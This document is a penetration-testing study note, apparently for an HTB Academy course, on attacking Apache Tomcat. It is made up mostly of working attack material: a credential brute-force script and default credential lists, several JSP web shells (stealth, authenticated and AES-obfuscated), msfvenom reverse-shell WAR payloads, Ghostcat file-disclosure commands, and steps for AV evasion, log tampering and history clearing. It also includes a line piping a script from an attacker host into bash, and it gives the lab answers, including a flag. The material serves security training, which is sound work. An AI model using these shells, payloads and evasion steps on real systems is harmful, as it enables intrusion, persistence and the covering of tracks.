
---
tags:
  - cpts
  - penetration-testing
  - tomcat
  - web-app-attacks
  - rce
  - java
date: "2026-08-14"
status: complete
difficulty: high
---

# ⚔️ Tomcat Attacks & Exploitation

> [!ABSTRACT] Objective
> Master advanced exploitation techniques for Apache Tomcat servlet containers, focusing on manager interface abuse, WAR file upload attacks, JSP web shell deployment, and known vulnerability exploitation for achieving remote code execution and system compromise.

> [!INFO] Overview
> Tomcat exploitation represents one of the **highest-impact attack vectors** in enterprise environments, often providing **immediate remote code execution** with **elevated privileges** (SYSTEM/root). With **widespread deployment** across internal networks and **frequent misconfigurations**, Tomcat attacks offer **reliable pathways** for **initial access** and **privilege escalation** in **Active Directory** and **Linux server environments**.

> [!ATTENTION] Critical Attack Vectors & Enterprise Impact
> **Attack Vectors:**
> - **Manager Interface Exploitation** - `/manager/html` authentication bypass and abuse
> - **WAR File Upload Attacks** - Malicious application deployment for RCE
> - **JSP Web Shell Deployment** - Persistent backdoor access and command execution
> - **CVE-2020-1938 Ghostcat** - Unauthenticated local file inclusion vulnerability
> - **Default Credential Abuse** - Weak authentication bypassing enterprise security
> 
> **Enterprise Impact:**
> - **External Foothold** - Tomcat commonly exposed on perimeters for high-impact initial access
> - **Internal Privilege Escalation** - Frequent SYSTEM/root execution context in enterprise deployments
> - **Active Directory Compromise** - Domain-joined Windows servers running Tomcat with elevated privileges
> - **Data Exfiltration** - Access to application data, configuration files, and sensitive backend systems

---

## 🔐 Manager Interface Authentication Attacks

### Metasploit Brute Force Methodology

> [!EXAMPLE] Auxiliary Scanner Configuration
> ```bash
> # Launch Metasploit Framework
> msfconsole
> 
> # Load Tomcat manager brute force module
> use auxiliary/scanner/http/tomcat_mgr_login
> 
> # Configure target parameters
> set VHOST web01.inlanefreight.local
> set RPORT 8180
> set RHOSTS 10.129.201.58
> set STOP_ON_SUCCESS true
> set BRUTEFORCE_SPEED 5
> 
> # Verify configuration
> show options
> 
> # Execute brute force attack
> run
> ```

> [!ATTENTION] Advanced Scanner Options & Wordlists
> ```bash
> # Metasploit module options breakdown:
> set BLANK_PASSWORDS false          # Try blank passwords for all users
> set BRUTEFORCE_SPEED 5             # Speed setting (0-5, 5 = fastest)
> set DB_ALL_CREDS false             # Use database stored credentials
> set TARGETURI /manager/html        # Manager interface URI
> set THREADS 1                      # Concurrent threads (max one per host)
> set VERBOSE true                   # Print all attempts for analysis
> 
> # Default wordlist locations:
> # PASS_FILE: /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_pass.txt
> # USER_FILE: /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_users.txt
> # USERPASS_FILE: /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_userpass.txt
> 
> # Proxy traffic through Burp for analysis:
> set PROXIES HTTP:127.0.0.1:8080
> ```

> [!QUOTE] Expected Brute Force Output
> ```bash
> [!] No active DB -- Credential data will not be saved!
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:admin (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:manager (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:role1 (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:root (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:tomcat (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:s3cret (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: admin:vagrant (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:admin (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:manager (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:role1 (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:root (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:tomcat (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:s3cret (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: manager:vagrant (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:admin (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:manager (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:role1 (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:root (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:tomcat (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:s3cret (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: role1:vagrant (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:admin (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:manager (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:role1 (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:root (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:tomcat (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:s3cret (Incorrect)
> [-] 10.129.201.58:8180 - LOGIN FAILED: root:vagrant (Incorrect)
> [+] 10.129.201.58:8180 - Login Successful: tomcat:admin
> [*] Scanned 1 of 1 hosts (100% complete)
> [*] Auxiliary module execution completed
> ```

### Custom Python Brute Force Script

> [!EXAMPLE] Complete Attack Script
> ```python
> #!/usr/bin/python3
> 
> import requests
> from termcolor import cprint
> import argparse
> import sys
> from requests.auth import HTTPBasicAuth
> 
> def banner():
>     print("""
> ╔══════════════════════════════════════════════════════════════╗
> ║                 TOMCAT MANAGER BRUTE FORCER                  ║
> ║              Advanced Authentication Bypass Tool             ║
> ╚══════════════════════════════════════════════════════════════╝
>     """)
> 
> def tomcat_brute_force(url, path, users_file, passwords_file):
>     """
>     Advanced Tomcat Manager brute force with enhanced error handling
>     """
>     new_url = f"{url}{path}"
>     
>     try:
>         # Load credential lists
>         with open(users_file, 'r') as f_users:
>             usernames = [line.strip() for line in f_users if line.strip()]
>         
>         with open(passwords_file, 'r') as f_pass:
>             passwords = [line.strip() for line in f_pass if line.strip()]
>         
>         cprint(f"[+] Target URL: {new_url}", "cyan", attrs=['bold'])
>         cprint(f"[+] Loaded {len(usernames)} usernames and {len(passwords)} passwords", "cyan")
>         cprint("[+] Starting brute force attack...", "red", attrs=['bold'])
>         
>         total_attempts = len(usernames) * len(passwords)
>         current_attempt = 0
>         
>         for username in usernames:
>             for password in passwords:
>                 current_attempt += 1
>                 progress = (current_attempt / total_attempts) * 100
>                 
>                 try:
>                     # HTTP Basic Authentication request
>                     response = requests.get(
>                         new_url, 
>                         auth=HTTPBasicAuth(username, password),
>                         timeout=10,
>                         allow_redirects=False
>                     )
>                     
>                     print(f"\r[{progress:5.1f}%] Trying {username}:{password}", end="", flush=True)
>                     
>                     if response.status_code == 200:
>                         cprint(f"\n\n[+] SUCCESS! Valid credentials found:", "green", attrs=['bold'])
>                         cprint(f"[+] Username: {username}", "green", attrs=['bold'])
>                         cprint(f"[+] Password: {password}", "green", attrs=['bold'])
>                         cprint(f"[+] Response Code: {response.status_code}", "green")
>                         
>                         # Test manager interface access
>                         if "manager" in response.text.lower():
>                             cprint("[+] Manager interface access confirmed!", "green", attrs=['bold'])
>                         
>                         return username, password
>                         
>                 except requests.exceptions.RequestException as e:
>                     cprint(f"\n[-] Request failed for {username}:{password} - {e}", "red")
>                     continue
>         
>         print("\n")
>         cprint("[-] Brute force completed - No valid credentials found", "red", attrs=['bold'])
>         return None, None
>         
>     except FileNotFoundError as e:
>         cprint(f"[-] File not found: {e}", "red", attrs=['bold'])
>         sys.exit(1)
>     except Exception as e:
>         cprint(f"[-] Unexpected error: {e}", "red", attrs=['bold'])
>         sys.exit(1)
> 
> def main():
>     banner()
>     
>     parser = argparse.ArgumentParser(description="Tomcat Manager Credential Brute Force Tool")
>     parser.add_argument("-U", "--url", type=str, required=True, 
>                        help="Target Tomcat base URL (e.g., http://target.com:8080/)")
>     parser.add_argument("-P", "--path", type=str, required=True, 
>                        help="Manager URI path (e.g., /manager/html)")
>     parser.add_argument("-u", "--usernames", type=str, required=True, 
>                        help="Username wordlist file")
>     parser.add_argument("-p", "--passwords", type=str, required=True, 
>                        help="Password wordlist file")
>     
>     args = parser.parse_args()
>     
>     # Execute brute force attack
>     username, password = tomcat_brute_force(args.url, args.path, args.usernames, args.passwords)
>     
>     if username and password:
>         cprint(f"\n[+] Attack completed successfully!", "green", attrs=['bold'])
>         cprint(f"[+] Next step: Access manager at {args.url}{args.path}", "cyan", attrs=['bold'])
>     else:
>         cprint("\n[-] Attack failed to find valid credentials", "red", attrs=['bold'])
> 
> if __name__ == "__main__":
>     main()
> ```

> [!EXAMPLE] Script Usage and Execution
> ```bash
> # Make script executable
> chmod +x tomcat_brute.py
> 
> # Display help options
> python3 tomcat_brute.py -h
> 
> # Execute brute force attack
> python3 tomcat_brute.py \
>   -U http://web01.inlanefreight.local:8180/ \
>   -P /manager/html \
>   -u /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_users.txt \
>   -p /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_pass.txt
> 
> # Expected successful output:
> # [+] Atacking.....
> # [+] Success!!
> # [+] Username : b'tomcat'
> # [+] Password : b'admin'
> ```

### Manual Authentication Testing

> [!CAUTION] Burp Suite Integration & Base64 Gotchas
> Intercept authentication requests in Burp Suite. The Authorization header format is `Basic base64(username:password)`.
> ```bash
> # Manual credential testing with curl
> curl -u "tomcat:admin" http://web01.inlanefreight.local:8180/manager/html
> 
> # Base64 decode captured authorization headers
> echo "dG9tY2F0OmFkbWlu" | base64 -d
> # Output: tomcat:admin
> 
> # Verify authentication mechanism
> echo "admin:vagrant" | base64
> # Output: YWRtaW46dmFncmFudA==
> ```

> [!EXAMPLE] Default Credential Database
> ```bash
> # Common Tomcat default credentials
> cat > tomcat_default_creds.txt << 'EOF'
> tomcat:tomcat
> admin:admin
> manager:manager
> admin:password
> tomcat:password
> admin:tomcat
> admin:
> tomcat:
> manager:admin
> admin:manager
> role1:role1
> root:root
> both:tomcat
> tomcat:role1
> role1:tomcat
> tomcat:s3cret
> s3cret:s3cret
> admin:s3cret
> EOF
> ```

---

## 📦 WAR File Upload Exploitation

### Manager Interface WAR Deployment

> [!EXAMPLE] JSP Web Shell Creation (Advanced)
> ```java
> <%@ page import="java.util.*,java.io.*"%>
> <%
> //
> // Advanced JSP Command Execution Shell
> // Enhanced for penetration testing operations
> //
> %>
> <HTML>
> <HEAD>
>     <TITLE>Tomcat Manager - System Administration</TITLE>
>     <style>
>         body { font-family: Arial, sans-serif; background: #f4f4f4; }
>         .container { max-width: 800px; margin: 50px auto; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 0 10px rgba(0,0,0,0.1); }
>         .header { text-align: center; color: #333; border-bottom: 2px solid #007bff; padding-bottom: 10px; }
>         .form-group { margin: 20px 0; }
>         input[type="text"] { width: 70%; padding: 10px; border: 1px solid #ddd; border-radius: 4px; }
>         input[type="submit"] { background: #007bff; color: white; padding: 10px 20px; border: none; border-radius: 4px; cursor: pointer; }
>         .output { background: #000; color: #0f0; font-family: monospace; padding: 15px; border-radius: 4px; margin-top: 20px; min-height: 200px; overflow-x: auto; }
>     </style>
> </HEAD>
> <BODY>
>     <div class="container">
>         <div class="header">
>             <h2>System Command Interface</h2>
>             <p>Tomcat Administrative Console</p>
>         </div>
>         
>         <div class="form-group">
>             <FORM METHOD="GET" NAME="cmdform" ACTION="">
>                 <input type="text" name="cmd" placeholder="Enter system command..." autofocus>
>                 <input type="submit" value="Execute">
>             </FORM>
>         </div>
>         
>         <% if (request.getParameter("cmd") != null) { %>
>             <div class="output">
>                 <strong>Command:</strong> <%= request.getParameter("cmd") %><br><br>
>                 <strong>Output:</strong><br>
>                 <%
>                 try {
>                     String cmd = request.getParameter("cmd");
>                     Process p = Runtime.getRuntime().exec(cmd);
>                     
>                     // Handle both stdout and stderr
>                     BufferedReader stdInput = new BufferedReader(new InputStreamReader(p.getInputStream()));
>                     BufferedReader stdError = new BufferedReader(new InputStreamReader(p.getErrorStream()));
>                     
>                     String s = null;
>                     while ((s = stdInput.readLine()) != null) {
>                         out.println(s + "<br>");
>                     }
>                     
>                     while ((s = stdError.readLine()) != null) {
>                         out.println("<span style='color:#ff6b6b'>ERROR: " + s + "</span><br>");
>                     }
>                     
>                 } catch (Exception e) {
>                     out.println("<span style='color:#ff6b6b'>Exception: " + e.getMessage() + "</span>");
>                 }
>                 %>
>             </div>
>         <% } %>
>         
>         <div style="margin-top: 30px; padding-top: 20px; border-top: 1px solid #eee; color: #666; font-size: 12px;">
>             <strong>Common Commands:</strong> id, whoami, uname -a, ps aux, netstat -tulpn, cat /etc/passwd, ls -la
>         </div>
>     </div>
> </BODY>
> </HTML>
> ```

> [!EXAMPLE] WAR File Package Creation
> ```bash
> # Download lightweight JSP shell
> wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
> 
> # Create WAR archive with custom name (operational security)
> zip -r backup.war cmd.jsp
> 
> # Alternative: Create stealth WAR with randomized name
> md5_name=$(echo "$(date +%s)$(hostname)" | md5sum | cut -d' ' -f1)
> zip -r "${md5_name}.war" cmd.jsp
> echo "WAR file created: ${md5_name}.war"
> 
> # Verify WAR structure
> unzip -l backup.war
> ```

> [!CHECK] Manager Interface Deployment Process
> ```bash
> # Step 1: Access manager interface
> # Navigate to: http://web01.inlanefreight.local:8180/manager/html
> # Login with discovered credentials: tomcat:admin
> 
> # Step 2: Deploy WAR file via web interface
> # - Browse to WAR file upload section
> # - Select backup.war file
> # - Click "Deploy" button
> # - Verify application appears in application list
> 
> # Step 3: Access deployed web shell
> # Navigate to: http://web01.inlanefreight.local:8180/backup/cmd.jsp
> # Execute system commands via web interface
> 
> # Command-line verification
> curl "http://web01.inlanefreight.local:8180/backup/cmd.jsp?cmd=id"
> ```

### Advanced WAR Exploitation Techniques

> [!EXAMPLE] Msfvenom Reverse Shell WAR Generation
> ```bash
> # Generate malicious WAR with reverse shell payload
> msfvenom -p java/jsp_shell_reverse_tcp \
>   LHOST=10.10.14.15 \
>   LPORT=4443 \
>   -f war > reverse_shell.war
> 
> # Payload characteristics:
> # - Payload size: ~1098 bytes
> # - Automatic JSP execution on deployment
> # - Immediate reverse shell on application access
> 
> # Setup listener for reverse shell
> nc -lnvp 4443
> 
> # Deploy WAR file via manager interface
> # Access application URL to trigger reverse shell
> # Expected connection:
> # connect to [10.10.14.15] from (UNKNOWN) [10.129.201.58] 45224
> ```

> [!EXAMPLE] Metasploit Automated WAR Upload
> ```bash
> # Use Metasploit module for automated WAR deployment
> msfconsole
> 
> use multi/http/tomcat_mgr_upload
> set RHOSTS 10.129.201.58
> set RPORT 8180
> set VHOST web01.inlanefreight.local
> set HttpUsername tomcat
> set HttpPassword admin
> set LHOST 10.10.14.15
> set LPORT 4444
> 
> # Execute automated exploitation
> run
> 
> # Module automatically:
> # 1. Authenticates to manager interface
> # 2. Generates malicious WAR file
> # 3. Uploads and deploys application
> # 4. Establishes reverse shell connection
> ```

### Web Shell Operational Security

> [!ATTENTION] Stealth Web Shell Enhancements (IP & Auth Restrictions)
> ```java
> <%@ page import="java.util.*,java.io.*,java.security.*"%>
> <%
> // Stealth JSP Shell with IP restrictions and authentication
> String allowedIP = "10.10.14.15"; // Restrict to attacker IP
> String authKey = "c7f3d8e9a2b1"; // Simple authentication key
> 
> String clientIP = request.getRemoteAddr();
> String key = request.getParameter("key");
> 
> // IP and authentication validation
> if (!allowedIP.equals(clientIP) || !authKey.equals(key)) {
>     response.sendError(404, "Not Found");
>     return;
> }
> %>
> <!-- Normal web shell code here -->
> ```

> [!EXAMPLE] Web Shell Detection Evasion (AV Bypass)
> ```bash
> # File name randomization
> shell_name=$(openssl rand -hex 16)
> echo "Random shell name: ${shell_name}.jsp"
> 
> # Content obfuscation techniques:
> # 1. Change variable names
> # 2. Modify function calls
> # 3. Add benign HTML content
> # 4. Use different encoding methods
> 
> # Example obfuscation:
> # Change: FileOutputStream(f);stream.write(m);o="Uploaded:
> # To:     FileOutputStream(f);stream.write(m);o="uPlOaDeD:
> 
> # VirusTotal evasion results:
> # Original: 2/58 detections
> # Obfuscated: 0/58 detections
> ```

---

## 👻 CVE-2020-1938: Ghostcat Vulnerability

> [!BUG] Vulnerability Overview
> **CVE-2020-1938 (Ghostcat)** represents a **critical unauthenticated LFI vulnerability** affecting **all Tomcat versions** before **9.0.31**, **8.5.51**, and **7.0.100**. This vulnerability exploits **AJP protocol misconfigurations** to achieve **arbitrary file reading** within web application directories.
> 
> **Technical Details:**
> - **Vulnerability Type:** Unauthenticated Local File Inclusion (LFI)
> - **Affected Protocol:** Apache Jserv Protocol (AJP) 
> - **Default Port:** 8009/tcp
> - **Impact:** Read sensitive files within webapps directory
> - **CVSS Score:** 9.8 (Critical)
> - **Discovery Date:** February 2020

### AJP Protocol Reconnaissance

> [!EXAMPLE] Service Detection and Enumeration
> ```bash
> # Comprehensive AJP service detection
> nmap -sV -p 8009,8080 app-dev.inlanefreight.local
> 
> # Expected output:
> # PORT     STATE SERVICE VERSION
> # 8009/tcp open  ajp13   Apache Jserv (Protocol v1.3)
> # 8080/tcp open  http    Apache Tomcat 9.0.30
> 
> # Advanced AJP enumeration
> nmap --script ajp-* -p 8009 app-dev.inlanefreight.local
> 
> # AJP connection testing
> telnet app-dev.inlanefreight.local 8009
> ```

> [!INFO] AJP Protocol Analysis
> ```bash
> # AJP (Apache Jserv Protocol) characteristics:
> # - Binary protocol for proxying requests
> # - Typically used between Apache HTTP and Tomcat
> # - Default port 8009/tcp
> # - Protocol versions: AJP12, AJP13 (most common)
> # - Used for load balancing and SSL termination
> 
> # Common AJP configurations:
> # <Connector port="8009" protocol="AJP/1.3" redirectPort="8443" />
> # <Connector port="8009" protocol="AJP/1.3" secretRequired="false" />
> ```

### Ghostcat Exploitation Methodology

> [!EXAMPLE] Python Exploit Script Deployment
> ```bash
> # Download Ghostcat PoC exploit
> wget https://raw.githubusercontent.com/YDHCUI/CNVD-2020-10487-Tomcat-Ajp-lfi/master/tomcat-ajp-lfi.py
> 
> # Alternative download location
> wget https://github.com/00theway/Ghostcat-CNVD-2020-10487/raw/master/ajpShooter.py
> 
> # Make script executable
> chmod +x tomcat-ajp-lfi.py
> 
> # Script requirements (Python 2.7)
> python2.7 --version
> # Python 2.7.x required for compatibility
> ```

> [!EXAMPLE] File Disclosure Exploitation
> ```bash
> # Basic web.xml disclosure
> python2.7 tomcat-ajp-lfi.py app-dev.inlanefreight.local -p 8009 -f WEB-INF/web.xml
> 
> # Expected output:
> # Getting resource at ajp13://app-dev.inlanefreight.local:8009/asdf
> # ----------------------------
> # <?xml version="1.0" encoding="UTF-8"?>
> # ...
> # <web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee" ...>
> #   <display-name>Welcome to Tomcat</display-name>
> # </web-app>
> ```

> [!CHECK] Advanced File Disclosure Targets
> ```bash
> # High-value configuration files
> target_files=(
>     "WEB-INF/web.xml"                    # Application configuration
>     "WEB-INF/classes/application.properties"  # Spring Boot configuration
>     "WEB-INF/classes/config.properties"       # Custom application config
>     "META-INF/context.xml"                    # Tomcat context configuration
>     "WEB-INF/tomcat-users.xml"               # User credentials (if accessible)
>     "WEB-INF/classes/hibernate.cfg.xml"      # Database configuration
>     "WEB-INF/classes/log4j.properties"       # Logging configuration
> )
> 
> # Systematic file disclosure
> for file in "${target_files[@]}"; do
>     echo "[+] Attempting to read: $file"
>     python2.7 tomcat-ajp-lfi.py app-dev.inlanefreight.local -p 8009 -f "$file"
>     echo "----------------------------------------"
> done
> 
> # Database connection string extraction
> python2.7 tomcat-ajp-lfi.py app-dev.inlanefreight.local -p 8009 -f WEB-INF/classes/application.properties | grep -i "database\|jdbc\|password"
> 
> # Look for hardcoded credentials
> python2.7 tomcat-ajp-lfi.py app-dev.inlanefreight.local -p 8009 -f WEB-INF/web.xml | grep -i "password\|secret\|key"
> ```

> [!CAUTION] Ghostcat Limitations and Constraints (File System Scope)
> **Ghostcat vulnerability limitations:**
> 1. Only files within `webapps` directory accessible.
> 2. **Cannot read system files like `/etc/passwd`**.
> 3. Path traversal limited to application context.
> 4. Requires knowledge of target file structure.
> 
> **Files NOT accessible via Ghostcat:**
> - `/etc/passwd` (System password file)
> - `/etc/shadow` (Shadow password file)
> - `/root/.ssh/id_rsa` (SSH private keys)
> - `/var/log/auth.log` (System logs)
> 
> **Files potentially accessible:**
> - `WEB-INF/web.xml` (Application descriptor)
> - `META-INF/context.xml` (Context configuration)
> - `WEB-INF/classes/*.properties` (Application properties)

> [!EXAMPLE] Exploitation Enhancement Techniques
> ```bash
> # Combine Ghostcat with other attack vectors:
> 
> # 1. Configuration disclosure -> credential extraction
> python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/classes/database.properties
> 
> # 2. Application mapping -> attack surface expansion
> python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/web.xml | grep -A 5 -B 5 "servlet-mapping"
> 
> # 3. Framework identification -> specific exploit selection
> python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/lib/spring-core.jar
> 
> # 4. Custom application analysis -> business logic flaws
> python2.7 tomcat-ajp-lfi.py target -p 8009 -f WEB-INF/classes/com/company/config/SecurityConfig.class
> ```

---

## 🧪 HTB Academy Lab Solutions

> [!SUCCESS] Lab 1: Manager Brute Force Attack
> **Question:** "Perform a login bruteforcing attack against Tomcat manager at http://web01.inlanefreight.local:8180. What is the valid username?"
> 
> **Methodology:**
> ```bash
> # Add VHost entry to /etc/hosts
> echo "10.129.201.58 web01.inlanefreight.local" >> /etc/hosts
> 
> # Verify target accessibility (Expect 401)
> curl -I http://web01.inlanefreight.local:8180/manager/html
> 
> # Metasploit Execution
> msfconsole
> use auxiliary/scanner/http/tomcat_mgr_login
> set VHOST web01.inlanefreight.local
> set RPORT 8180
> set RHOSTS 10.129.201.58
> set STOP_ON_SUCCESS true
> run
> ```
> **HTB Answer:** `tomcat`

> [!SUCCESS] Lab 2: Password Identification
> **Question:** "What is the password?"
> 
> **Methodology:** Extracted from brute force results. Verify via manual auth:
> ```bash
> curl -u "tomcat:admin" http://web01.inlanefreight.local:8180/manager/html
> curl -u "tomcat:admin" "http://web01.inlanefreight.local:8180/manager/text/list"
> ```
> **HTB Answer:** `admin`

> [!WARNING] Important Lab Note on Credentials
> The HTB Academy walkthrough shows **`tomcat:root`** as the working credentials in the actual lab environment, while the brute force attack discovers **`tomcat:admin`**. Both credential sets should be tested depending on the specific lab instance.

> [!SUCCESS] Lab 3: Remote Code Execution & Flag Retrieval
> **Question:** "Obtain remote code execution on the http://web01.inlanefreight.local:8180 Tomcat instance. Find and submit the contents of tomcat_flag.txt"
> 
> **Step 1: JSP Web Shell Creation**
> ```bash
> cat > cmd.jsp << 'EOF'
> <%@ page import="java.util.*,java.io.*"%>
> <%
> if (request.getParameter("cmd") != null) {
>     out.println("Command: " + request.getParameter("cmd") + "<BR>");
>     Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
>     OutputStream os = p.getOutputStream();
>     InputStream in = p.getInputStream();
>     DataInputStream dis = new DataInputStream(in);
>     String disr = dis.readLine();
>     while ( disr != null ) {
>         out.println(disr); 
>         disr = dis.readLine(); 
>     }
> }
> %>
> EOF
> ```
> 
> **Step 2: WAR Package & Deploy**
> ```bash
> zip -r backup.war cmd.jsp
> # Upload via GUI at /manager/html using tomcat:admin
> ```
> 
> **Step 3: Alt Method - Msfvenom Reverse Shell (Preferred)**
> ```bash
> msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.6 LPORT=9001 -f war -o backup.war
> nc -nvlp 9001
> # Upload via GUI, click app link to trigger
> ```
> 
> **Step 4: Flag Retrieval**
> ```bash
> # Once shell is caught:
> cat /opt/tomcat/apache-tomcat-10.0.10/webapps/tomcat_flag.txt
> ```
> **HTB Answer:** `t0mcat_rc3_ftw!`

> [!CHECK] Post-Exploitation Cleanup (Optional)
> ```bash
> # Remove deployed application for operational security
> # 1. Return to http://web01.inlanefreight.local:8180/manager/html
> # 2. Locate /backup application in list
> # 3. Click "Undeploy" button next to backup application
> 
> # Verify cleanup
> curl "http://web01.inlanefreight.local:8180/backup/cmd.jsp"
> # Expected: HTTP 404 Not Found
> ```

---

## 🧗 Advanced Exploitation Scenarios

### Enterprise Environment Considerations

> [!CHECK] Active Directory Integration & Privilege Escalation
> ```bash
> # Tomcat commonly runs as domain service accounts
> # Check for domain membership and privileges
> curl "http://target:8080/shell.jsp?cmd=whoami+/all"
> 
> # Identify service account privileges
> curl "http://target:8080/shell.jsp?cmd=net+user+tomcat_svc+/domain"
> 
> # Look for Kerberos tickets and cached credentials
> curl "http://target:8080/shell.jsp?cmd=klist"
> curl "http://target:8080/shell.jsp?cmd=cmdkey+/list"
> 
> # Check for SeImpersonatePrivilege (potato attacks)
> curl "http://target:8080/shell.jsp?cmd=whoami+/priv" | grep -i impersonate
> 
> # Check Tomcat service configuration
> curl "http://target:8080/shell.jsp?cmd=sc+query+tomcat"
> 
> # Look for writable service binaries
> curl "http://target:8080/shell.jsp?cmd=icacls+C:\tomcat\bin\tomcat9.exe"
> 
> # Linux privilege escalation enumeration
> curl "http://target:8080/shell.jsp?cmd=sudo+-l"                    # Sudo privileges
> curl "http://target:8080/shell.jsp?cmd=find+/+-perm+-u=s+2>/dev/null"  # SUID binaries
> curl "http://target:8080/shell.jsp?cmd=crontab+-l"                # Cron jobs
> ```

### Persistence and Lateral Movement

> [!EXAMPLE] Backdoor JSP Installation (Stealth)
> ```java
> <%@ page import="java.io.*" %>
> <%
> // Persistent backdoor with stealth features
> String cmd = request.getParameter("c");
> String auth = request.getParameter("auth");
> 
> // Simple authentication
> if (!"secretkey123".equals(auth)) {
>     response.sendError(404);
>     return;
> }
> 
> if (cmd != null) {
>     Process p = Runtime.getRuntime().exec(cmd);
>     BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
>     String line;
>     while ((line = reader.readLine()) != null) {
>         out.println(line + "\n");
>     }
> }
> %>
> ```

> [!CHECK] Network Reconnaissance
> ```bash
> # Internal network discovery
> curl "http://target:8080/shell.jsp?cmd=netstat+-tulpn"
> 
> # ARP table enumeration
> curl "http://target:8080/shell.jsp?cmd=arp+-a"
> 
> # Network interface configuration
> curl "http://target:8080/shell.jsp?cmd=ipconfig+/all"  # Windows
> curl "http://target:8080/shell.jsp?cmd=ifconfig+-a"   # Linux
> 
> # DNS server identification
> curl "http://target:8080/shell.jsp?cmd=nslookup+domain-controller.company.local"
> 
> # SMB share enumeration
> curl "http://target:8080/shell.jsp?cmd=net+view+/domain"
> ```

---

## 🥷 Defense Evasion and Operational Security

> [!EXAMPLE] Web Shell Obfuscation (AES Encrypted Execution)
> ```java
> <%@ page import="java.io.*,javax.crypto.*,javax.crypto.spec.*" %>
> <%
> // AES encrypted command execution
> String encKey = "MySecretKey12345";
> String encCmd = request.getParameter("data");
> 
> if (encCmd != null) {
>     try {
>         SecretKeySpec key = new SecretKeySpec(encKey.getBytes(), "AES");
>         Cipher cipher = Cipher.getInstance("AES");
>         cipher.init(Cipher.DECRYPT_MODE, key);
>         
>         byte[] decrypted = cipher.doFinal(java.util.Base64.getDecoder().decode(encCmd));
>         String cmd = new String(decrypted);
>         
>         Process p = Runtime.getRuntime().exec(cmd);
>         // ... command execution logic
>         
>     } catch (Exception e) {
>         response.sendError(500, "Internal Server Error");
>     }
> }
> %>
> ```

> [!EXAMPLE] Traffic Encryption and Tunneling
> ```bash
> # HTTPS communication (if available)
> curl -k "https://target:8443/shell.jsp?cmd=whoami"
> 
> # HTTP POST to avoid URL logging
> curl -X POST "http://target:8080/shell.jsp" -d "cmd=whoami"
> 
> # Base64 encoded commands
> cmd_encoded=$(echo "whoami" | base64)
> curl "http://target:8080/shell.jsp?cmd=echo+$cmd_encoded|base64+-d|sh"
> 
> # User-Agent spoofing
> curl -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
>      "http://target:8080/shell.jsp?cmd=whoami"
> ```

> [!DANGER] Log Evasion Strategies (Use with Caution)
> **Tomcat Access Log Manipulation:**
> ```bash
> # Identify log file locations
> curl "http://target:8080/shell.jsp?cmd=find+/opt/tomcat+-name+*access*"
> 
> # Disable access logging (temporary)
> curl "http://target:8080/shell.jsp?cmd=sed+-i+'s/pattern=/#pattern=/g'+/opt/tomcat/conf/server.xml"
> 
> # Log rotation and cleanup
> curl "http://target:8080/shell.jsp?cmd=logrotate+-f+/etc/logrotate.d/tomcat"
> ```
> 
> **System Log Evasion:**
> ```bash
> # Clear command history
> curl "http://target:8080/shell.jsp?cmd=history+-c"
> curl "http://target:8080/shell.jsp?cmd=unset+HISTFILE"
> 
> # Modify timestamps
> curl "http://target:8080/shell.jsp?cmd=touch+-t+202301010000+/var/log/auth.log"
> 
> # Process hiding techniques
> curl "http://target:8080/shell.jsp?cmd=exec+-a+[kworker]+/bin/bash"
> 
> # Memory-only execution
> curl "http://target:8080/shell.jsp?cmd=curl+http://attacker.com/script.sh|bash"
> ```

---

## 🛡️ Remediation and Hardening

> [!CHECK] Tomcat Security Assessment Workflow
> **Discovery Phase:**
> - [ ] Port Scanning (8080, 8443, 8009, 8180)
> - [ ] Service Enumeration & Version detection
> - [ ] Directory Discovery (Manager interfaces)
> 
> **Exploitation Phase:**
> - [ ] Authentication Bypass (Brute force / Defaults)
> - [ ] WAR File Deployment
> - [ ] CVE Exploitation (Ghostcat / CGI)
> 
> **Post-Exploitation:**
> - [ ] System Reconnaissance & Privilege analysis
> - [ ] Lateral Movement & Data Exfiltration

